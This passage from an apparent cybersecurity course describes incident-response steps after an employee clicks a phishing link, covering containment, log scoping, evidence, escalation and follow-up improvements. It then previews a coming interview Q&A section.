Treat it as a possible incident. First, contain: reset the password, revoke active sessions and tokens, and check that MFA is still the employee's own (attackers register their own factor). Scope: search mail logs for other recipients of the same message and delete or quarantine it; search sign-in logs for the account for new locations, new devices, forwarding rules and unusual access since the click; check whether the employee's machine downloaded anything. Preserve the message and logs as evidence with a timeline in UTC. If you find misuse, raise the severity, assign an incident commander and follow the runbook (which may include notifying privacy or legal). Finish with eradication (remove forwarding rules and attacker-created factors), a short blameless review, and improvements: phishing-resistant MFA, safe-link scanning, a reporting button and training that rewards reporting quickly.

### What comes next

You can now describe how a security team collects and protects logs, turns them into alerts, runs an incident with evidence and a timeline, ranks vulnerabilities beyond a score, uses threat intelligence with care, and tests its own defences through pentests, memory-safety labs and purple exercises, while knowing where and how to practise legally and how to plan your next 12 months. The next section, **Interview Q&A**, gathers about 150 short, checked questions and model answers across the whole course, from networking basics and TLS to incident response and scenario design, so you can rehearse answering aloud the things you have just learnt to do.
